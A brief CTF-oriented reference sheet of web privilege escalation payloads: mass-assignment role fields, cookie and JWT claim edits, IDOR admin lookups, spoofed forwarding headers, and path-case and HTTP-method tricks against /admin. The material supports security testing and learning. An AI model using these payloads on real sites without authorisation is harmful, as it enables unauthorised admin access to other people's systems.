# Privilege Escalation (Web) Reference

## Common Web Privilege Escalation Techniques

### 1. Mass Assignment / Parameter Pollution
```
# Hidden fields in registration/profile forms
POST /register
username=user&password=pass&role=admin
username=user&password=pass&isAdmin=true
username=user&password=pass&is_staff=1
username=user&password=pass&privilege=admin
username=user&password=pass&access_level=9

# JSON API
{"username":"user","password":"pass","role":"admin"}
{"username":"user","password":"pass","admin":true}
```

### 2. Cookie/Token Manipulation
```
# Decode and modify cookies
role=user → role=admin
isAdmin=0 → isAdmin=1
user_type=regular → user_type=administrator

# JWT claims
{"role": "user"} → {"role": "admin"}
{"sub": "user123"} → {"sub": "admin"}
{"is_admin": false} → {"is_admin": true}
```

### 3. IDOR to Admin
```
# Access admin profile/settings via direct reference
GET /api/users/1          (admin is usually ID 1)
GET /profile?id=admin
GET /api/settings?user=admin
```

### 4. HTTP Header Injection
```
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Original-URL: /admin
X-Custom-IP-Authorization: 127.0.0.1
X-User-ID: 1
X-User-Role: admin
```

### 5. URL-Based Bypass
```
/admin → 403
/Admin → 200
/ADMIN → 200  
/admin/ → 200
/admin/. → 200
/./admin → 200
/admin%20 → 200
/admin%09 → 200
/admin..;/ → 200
```

### 6. Method-Based Bypass
```
GET /admin → 403
POST /admin → 200
PUT /admin → 200
PATCH /admin → 200
```

## CTF Tips
- Always check for hidden form fields in page source
- Decode ALL cookies (base64, URL encoding, JWT)
- Try accessing admin endpoints directly after regular login
- Check if the app uses client-side role checks (easily bypassed)
- Registration forms may accept role/admin parameters not shown in UI
